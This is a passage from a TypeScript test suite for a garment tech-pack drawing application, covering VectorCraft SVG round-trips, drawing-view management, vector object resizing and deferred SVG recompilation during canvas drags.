  assert.match(syncResult.serializedSvg, /<path[\s>]/);
  assert.ok(executedCommands.some((c) => c.cmd === 'document.json'));
  assert.ok(executedCommands.some((c) => c.cmd === 'document.serialize'));

  // Also verify live /tmp/techpack.sqlite starter project remains 100% intact
  const liveBackupCheck = devBackupRecoveryService.createConsistentDevelopmentBackup('post-milestone4-test-verify');
  const liveRestoreCheck = devBackupRecoveryService.verifyIsolatedRestore(liveBackupCheck.sqliteSnapshotPath);
  assert.equal(liveRestoreCheck.starterProjectPreserved, true);
  assert.equal(liveRestoreCheck.starterProjectOwnerUnchanged, true);
});

test('Milestone 4.6: VectorCraft Live Read-Back, SVG Preservation Round-Trip, View Controls & Canvas Resize Operations', async () => {
  // 1. readVectorCraftWasmDrawing reads edited SVG + document JSON and rejects invalid SVG
  const editedSvg =
    '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1000 620"><path id="vc-edited-seam" d="M 100 100 L 400 220"/></svg>';
  const mockReadApi: Pick<VectorCraftWasmGlobal, 'execute'> = {
    async execute(cmd) {
      if (cmd === 'document.serialize') return { text: editedSvg };
      if (cmd === 'document.json') return { version: 4, title: 'edited-flat.svg', layers: [{ id: 1, name: 'Edited' }] };
      return {};
    },
  };
  const readResult = await readVectorCraftWasmDrawing(mockReadApi);
  assert.equal(readResult.serializedSvg, editedSvg);
  assert.equal(readResult.nativeDocJson.title, 'edited-flat.svg');

  const invalidSvgApi: Pick<VectorCraftWasmGlobal, 'execute'> = {
    async execute(cmd) {
      if (cmd === 'document.serialize') return { text: 'not-an-svg-payload' };
      return {};
    },
  };
  await assert.rejects(() => readVectorCraftWasmDrawing(invalidSvgApi), /valid SVG/);

  // 2. VectorCraft SVG is preserved across ensureHydratedDrawingDoc, exportStandaloneSvg, and syncDrawingDocToVectorCraftWasm
  const baseDoc = drawingDocumentService.createBlankDrawing('front', 'VC Roundtrip Flat', 'training_apparel');
  const savedVcDoc = ensureHydratedDrawingDoc(
    {
      ...baseDoc,
      engineAdapter: 'vectorcraft_wasm_v023',
      svgPayload: editedSvg,
      vectorcraftNativeJson: JSON.stringify(readResult.nativeDocJson),
    },
    'training_apparel',
  );
  assert.equal(savedVcDoc.svgPayload, editedSvg, 'ensureHydratedDrawingDoc preserves saved VectorCraft svgPayload');
  assert.equal(
    drawingDocumentService.exportStandaloneSvg(savedVcDoc),
    editedSvg,
    'exportStandaloneSvg returns preserved VectorCraft SVG',
  );

  let reopenedSvg = '';
  let reopenedName = '';
  const reopenSync = await syncDrawingDocToVectorCraftWasm(
    {
      async execute(cmd) {
        if (cmd === 'document.json') return { title: reopenedName };
        if (cmd === 'document.serialize') return { text: reopenedSvg };
        return {};
      },
      openFile(name, bytes) {
        reopenedName = name;
        reopenedSvg = new TextDecoder().decode(bytes);
        return true;
      },
    },
    savedVcDoc,
  );
  assert.equal(reopenedSvg, editedSvg, 'syncDrawingDocToVectorCraftWasm re-sends preserved VectorCraft SVG');
  assert.equal(reopenSync.serializedSvg, editedSvg);

  // 3. View management: side & interior creation, rename (with 120-char clamp), and delete (with next selection & link sync)
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'run-m4-views-'));
  const store = new SqliteTechPackStore(path.join(tmpDir, 'views.sqlite'));
  let project = await store.createProject(alphaActor, {
    styleCode: 'RUN-M4-VIEWS',
    styleName: 'Five-View Shell',
    categoryId: 'jackets_outerwear',
  });
  fs.rmSync(tmpDir, { recursive: true, force: true });

  const sideRes = addDrawingView(project, 'side');
  project = sideRes.project;
  assert.equal(sideRes.created.viewType, 'side');

  const interiorRes = addDrawingView(project, 'interior');
  project = interiorRes.project;
  assert.equal(interiorRes.created.viewType, 'interior');

  // Rename with >120 chars clamps cleanly; blank title is ignored
  const longTitle = 'A'.repeat(MAX_DRAWING_TITLE_LENGTH + 25);
  project = renameDrawingView(project, sideRes.created.id, `  ${longTitle}  `);
  const renamedSide = must(
    project.drawings.find((d) => d.id === sideRes.created.id),
    'renamed side drawing',
  );
  assert.equal(renamedSide.title.length, MAX_DRAWING_TITLE_LENGTH);

  const afterBlankRename = renameDrawingView(project, sideRes.created.id, '   ');
  assert.equal(
    must(
      afterBlankRename.drawings.find((d) => d.id === sideRes.created.id),
      'side drawing after blank rename',
    ).title,
    renamedSide.title,
  );

  // Delete middle view selects next remaining view; deleting all views yields null
  const delSide = deleteDrawingView(project, sideRes.created.id);
  project = delSide.project;
  assert.ok(!project.drawings.some((d) => d.id === sideRes.created.id));
  assert.equal(delSide.nextSelectedDrawingId, interiorRes.created.id);

  let lastNextId: string | null = delSide.nextSelectedDrawingId;
  for (const d of [...project.drawings]) {
    const res = deleteDrawingView(project, d.id);
    project = res.project;
    lastNextId = res.nextSelectedDrawingId;
  }
  assert.equal(project.drawings.length, 0);
  assert.equal(lastNextId, null);

  // 4. vectorCadOperations.resizeObject: rect, line, bezier_path, min 4px, locked guard
  let cadDoc = vectorCadOperations.addVectorShape(baseDoc, {
    kind: 'rect',
    name: 'Resizable Pocket',
    layerId: 'lyr_trims',
    x: 200,
    y: 150,
    width: 100,
    height: 80,
  });
  const rectId = cadDoc.vectorObjects[cadDoc.vectorObjects.length - 1].id;

  cadDoc = vectorCadOperations.resizeObject(cadDoc, rectId, { x: 180, y: 140, width: 160, height: 120 });
  const resizedRect = must(
    cadDoc.vectorObjects.find((o) => o.id === rectId),
    'resized rect',
  );
  assert.equal(resizedRect.x, 180);
  assert.equal(resizedRect.y, 140);
  assert.equal(resizedRect.width, 160);
  assert.equal(resizedRect.height, 120);

  // Minimum 4px enforcement on rect
  cadDoc = vectorCadOperations.resizeObject(cadDoc, rectId, { width: 1, height: 2 });
  const minRect = must(
    cadDoc.vectorObjects.find((o) => o.id === rectId),
    'min rect',
  );
  assert.equal(minRect.width, 4);
  assert.equal(minRect.height, 4);

  // Line endpoint resize and <4px guard
  cadDoc = vectorCadOperations.addVectorShape(cadDoc, {
    kind: 'line',
    name: 'Resizable Seam',
    layerId: 'lyr_seams',
    x: 100,
    y: 200,
    x2: 260,
    y2: 200,
    width: 160,
    height: 0,
  });
  const lineId = cadDoc.vectorObjects[cadDoc.vectorObjects.length - 1].id;
  cadDoc = vectorCadOperations.resizeObject(cadDoc, lineId, { x: 120, y: 210, x2: 340, y2: 250 });
  const resizedLine = must(
    cadDoc.vectorObjects.find((o) => o.id === lineId),
    'resized line',
  );
  assert.equal(resizedLine.x, 120);
  assert.equal(resizedLine.y, 210);
  assert.equal(resizedLine.x2, 340);
  assert.equal(resizedLine.y2, 250);
  assert.equal(resizedLine.width, 220);
  assert.equal(resizedLine.height, 40);

  // Line shorter than 4px is ignored
  cadDoc = vectorCadOperations.resizeObject(cadDoc, lineId, { x: 120, y: 210, x2: 121, y2: 211 });
  assert.equal(
    must(
      cadDoc.vectorObjects.find((o) => o.id === lineId),
      'line after ignored short resize',
    ).x2,
    340,
  );

  // Bezier path proportional scaling
  cadDoc = vectorCadOperations.addVectorShape(cadDoc, {
    kind: 'bezier_path',
    name: 'Resizable Dart',
    layerId: 'lyr_seams',
    x: 100,
    y: 100,
    width: 100,
    height: 100,
    points: [
      { id: 'p1', x: 100, y: 100, pointType: 'corner' },
      { id: 'p2', x: 200, y: 200, handleInX: 150, handleInY: 150, pointType: 'smooth' },
    ],
  });
  const pathId = cadDoc.vectorObjects[cadDoc.vectorObjects.length - 1].id;
  cadDoc = vectorCadOperations.resizeObject(cadDoc, pathId, { x: 100, y: 100, width: 200, height: 50 });
  const resizedPath = must(
    cadDoc.vectorObjects.find((o) => o.id === pathId),
    'resized path',
  );
  assert.equal(resizedPath.points[1].x, 300);
  assert.equal(resizedPath.points[1].y, 150);
  assert.equal(resizedPath.points[1].handleInX, 200);
  assert.equal(resizedPath.points[1].handleInY, 125);

  // Locked object is not resized
  cadDoc = ensureHydratedDrawingDoc({
    ...cadDoc,
    vectorObjects: cadDoc.vectorObjects.map((o) => (o.id === rectId ? { ...o, locked: true } : o)),
  });
  cadDoc = vectorCadOperations.resizeObject(cadDoc, rectId, { width: 300, height: 300 });
  assert.equal(
    must(
      cadDoc.vectorObjects.find((o) => o.id === rectId),
      'locked rect',
    ).width,
    4,
  );
});

test('Milestone 4.7: Deferred SVG compilation and hashing during live canvas drags', () => {
  let baseDoc = drawingDocumentService.createBlankDrawing(
    'front',
    'RUN-M4-DRAG — Multi-Layer Flat',
    'hoodies_sweatshirts',
  );
  baseDoc = vectorCadOperations.addVectorShape(baseDoc, {
    kind: 'rect',
    name: 'Chest Pocket',
    layerId: 'lyr_trims',
    x: 400,
    y: 180,
    width: 90,
    height: 100,
    radius: 4,
    seamStyle: 'single_needle_topstitch',
  });
  const targetObjId = baseDoc.vectorObjects[baseDoc.vectorObjects.length - 1].id;
  baseDoc = drawingDocumentService.addOrUpdateAnnotation(baseDoc, {
    id: 'ann_drag_pin',
    viewType: 'front',
    label: 'Chest Pocket Placement',
    annotationKind: 'callout_pom',
    leaderStyle: 'elbow_arrow',
    anchorX: 420,
    anchorY: 200,
    targetX: 540,
    targetY: 150,
    notes: '',
  });

  // 1. transformObjects with deferRehydration updates geometry without recompiling SVG or hash
  const deferredMove = vectorCadOperations.transformObjects(
    baseDoc,
    [targetObjId],
    { dx: 40, dy: -20 },
    '2026-12-18T12:00:00.000Z',
    { deferRehydration: true },
  );
  const movedObj = must(
    deferredMove.vectorObjects.find((o) => o.id === targetObjId),
    'deferred moved object',
  );
  assert.equal(movedObj.x, 440);
  assert.equal(movedObj.y, 160);
  assert.equal(deferredMove.svgPayload, baseDoc.svgPayload, 'Deferred object drag does not recompile svgPayload');
  assert.equal(
    deferredMove.contentSha256,
    baseDoc.contentSha256,
    'Deferred object drag does not recompute contentSha256',
  );

  // Committing via ensureHydratedDrawingDoc matches eager transformObjects byte-for-byte
  const committedMove = ensureHydratedDrawingDoc(deferredMove, 'hoodies_sweatshirts');
  const eagerMove = vectorCadOperations.transformObjects(
    baseDoc,
    [targetObjId],
    { dx: 40, dy: -20 },
    '2026-12-18T12:00:00.000Z',
  );
  assert.notEqual(committedMove.svgPayload, baseDoc.svgPayload);
  assert.notEqual(committedMove.contentSha256, baseDoc.contentSha256);
  assert.equal(committedMove.svgPayload, eagerMove.svgPayload);
  assert.equal(committedMove.contentSha256, eagerMove.contentSha256);

  // 2. addOrUpdateAnnotation with deferRehydration updates coordinates without recompiling SVG or hash
  const existingPin = must(
    baseDoc.annotations.find((a) => a.id === 'ann_drag_pin'),
    'existing drag pin',
  );
  const deferredPin = drawingDocumentService.addOrUpdateAnnotation(
    baseDoc,
    { ...existingPin, anchorX: 460, anchorY: 230 },
    { deferRehydration: true },
  );
  const movedPin = must(
    deferredPin.annotations.find((a) => a.id === 'ann_drag_pin'),
    'deferred moved pin',
  );
  assert.equal(movedPin.anchorX, 460);
  assert.equal(movedPin.anchorY, 230);
  assert.equal(movedPin.visualCanvasDistancePx, Math.round(Math.hypot(540 - 460, 150 - 230) * 100) / 100);
  assert.equal(deferredPin.svgPayload, baseDoc.svgPayload, 'Deferred pin drag does not recompile svgPayload');
  assert.equal(deferredPin.contentSha256, baseDoc.contentSha256, 'Deferred pin drag does not recompute contentSha256');

  // Commit-time validation still rejects invalid annotation payloads when skipValidation is false
  assert.throws(() => {
    drawingDocumentService.addOrUpdateAnnotation(
      baseDoc,
      { ...existingPin, anchorX: Number.NaN },
      { deferRehydration: true, skipValidation: false },
    );
  });

  const committedPinDraft = drawingDocumentService.addOrUpdateAnnotation(
    baseDoc,
    { ...existingPin, anchorX: 460, anchorY: 230 },
    { deferRehydration: true, skipValidation: false },
  );
  assert.equal(committedPinDraft.svgPayload, baseDoc.svgPayload);
  const committedPin = ensureHydratedDrawingDoc(committedPinDraft, 'hoodies_sweatshirts');
  const eagerPin = drawingDocumentService.addOrUpdateAnnotation(baseDoc, {
    ...existingPin,
    anchorX: 460,
    anchorY: 230,
  });
  assert.equal(committedPin.svgPayload, eagerPin.svgPayload);
  assert.equal(committedPin.contentSha256, eagerPin.contentSha256);

  // 3. Multi-layer compileDrawingToSvg Map grouping preserves layer order and visibility
  const multiLayerDoc = ensureHydratedDrawingDoc({
    ...baseDoc,
    layers: [
      { id: 'lyr_b', name: 'Layer B', role: 'seams_stitching', visible: true, locked: false, opacity: 1, order: 2 },
      { id: 'lyr_a', name: 'Layer A', role: 'silhouette_contour', visible: true, locked: false, opacity: 1, order: 1 },
      {
        id: 'lyr_hidden',
        name: 'Hidden Layer',
        role: 'trims_hardware',
        visible: false,
        locked: false,
        opacity: 1,
        order: 0,
      },
    ],
    vectorObjects: [
      { ...movedObj, id: 'obj_vis_b', layerId: 'lyr_b', visible: true },
      { ...movedObj, id: 'obj_hid_b', layerId: 'lyr_b', visible: false },
      { ...movedObj, id: 'obj_vis_a', layerId: 'lyr_a', visible: true },
      { ...movedObj, id: 'obj_in_hidden_layer', layerId: 'lyr_hidden', visible: true },
    ],
  });
  const compiledMulti = compileDrawingToSvg(multiLayerDoc);
  const idxA = compiledMulti.indexOf('id="obj_vis_a"');
  const idxB = compiledMulti.indexOf('id="obj_vis_b"');
  assert.ok(idxA > 0 && idxB > idxA, 'Visible layers are emitted in ascending order');
  assert.equal(compiledMulti.includes('id="obj_hid_b"'), false, 'Hidden objects are excluded');
  assert.equal(compiledMulti.includes('id="obj_in_hidden_layer"'), false, 'Hidden layers are excluded');

  // 4. Multi-layer drag frame timing regression check (60-frame object + pin drags)
  const benchLayers = Array.from({ length: 12 }, (_, i) => ({
    id: `lyr_bench_${i}`,
    name: `Bench Layer ${i}`,
    role: 'seams_stitching' as const,
    visible: true,
    locked: false,
    opacity: 1,
    order: i,
  }));
  const benchObjects = Array.from({ length: 300 }, (_, i) => ({
    ...movedObj,
    id: `obj_bench_${i}`,
    layerId: `lyr_bench_${i % benchLayers.length}`,
    name: `Bench Object ${i}`,
    x: 100 + (i % 20) * 30,
    y: 80 + Math.floor(i / 20) * 25,
    visible: true,
  }));
  const benchAnnotations = Array.from({ length: 50 }, (_, i) => ({
    ...existingPin,
    id: `ann_bench_${i}`,
    badgeNumber: i + 1,
    anchorX: 120 + (i % 10) * 40,
    anchorY: 100 + Math.floor(i / 10) * 50,
    targetX: 200 + (i % 10) * 40,
    targetY: 70 + Math.floor(i / 10) * 50,
  }));
  const benchDoc = ensureHydratedDrawingDoc({
    ...baseDoc,
    layers: benchLayers,
    vectorObjects: benchObjects,
    annotations: benchAnnotations,
  });

  const frames = 60;
  const eagerObjStart = performance.now();
  let eagerObjLast = benchDoc;
  for (let f = 1; f <= frames; f++) {
    eagerObjLast = vectorCadOperations.transformObjects(benchDoc, ['obj_bench_0'], { dx: f * 2, dy: f });
  }
  const eagerObjMs = performance.now() - eagerObjStart;

  const deferredObjStart = performance.now();
  let deferredObjLast = benchDoc;
  for (let f = 1; f <= frames; f++) {
    deferredObjLast = vectorCadOperations.transformObjects(benchDoc, ['obj_bench_0'], { dx: f * 2, dy: f }, undefined, {
      deferRehydration: true,
    });
  }
  const deferredObjCommitted = ensureHydratedDrawingDoc(deferredObjLast);
  const deferredObjMs = performance.now() - deferredObjStart;

  assert.equal(deferredObjCommitted.svgPayload, eagerObjLast.svgPayload);
  assert.equal(deferredObjCommitted.contentSha256, eagerObjLast.contentSha256);
  assert.ok(
    deferredObjMs < eagerObjMs,
    `Deferred object drag (${deferredObjMs.toFixed(2)}ms) should be faster than eager (${eagerObjMs.toFixed(2)}ms)`,
  );

  const benchPin = benchDoc.annotations[0];
  const eagerPinStart = performance.now();
  let eagerPinLast = benchDoc;
  for (let f = 1; f <= frames; f++) {
    eagerPinLast = drawingDocumentService.addOrUpdateAnnotation(benchDoc, {
      ...benchPin,
      anchorX: benchPin.anchorX + f * 2,
      anchorY: benchPin.anchorY + f,
    });
  }
  const eagerPinMs = performance.now() - eagerPinStart;

  const deferredPinStart = performance.now();
  let deferredPinLast = benchDoc;
  for (let f = 1; f < frames; f++) {
    deferredPinLast = drawingDocumentService.addOrUpdateAnnotation(
      benchDoc,
      {
        ...benchPin,
        anchorX: benchPin.anchorX + f * 2,
        anchorY: benchPin.anchorY + f,
      },
      { deferRehydration: true },
    );
  }
  deferredPinLast = drawingDocumentService.addOrUpdateAnnotation(
    benchDoc,
    {
      ...benchPin,
      anchorX: benchPin.anchorX + frames * 2,
      anchorY: benchPin.anchorY + frames,
    },
    { deferRehydration: true, skipValidation: false },
  );
  const deferredPinCommitted = ensureHydratedDrawingDoc(deferredPinLast);
  const deferredPinMs = performance.now() - deferredPinStart;

  assert.equal(deferredPinCommitted.svgPayload, eagerPinLast.svgPayload);
  assert.equal(deferredPinCommitted.contentSha256, eagerPinLast.contentSha256);
  assert.ok(
    deferredPinMs < eagerPinMs,
    `Deferred pin drag (${deferredPinMs.toFixed(2)}ms) should be faster than eager (${eagerPinMs.toFixed(2)}ms)`,
  );
});
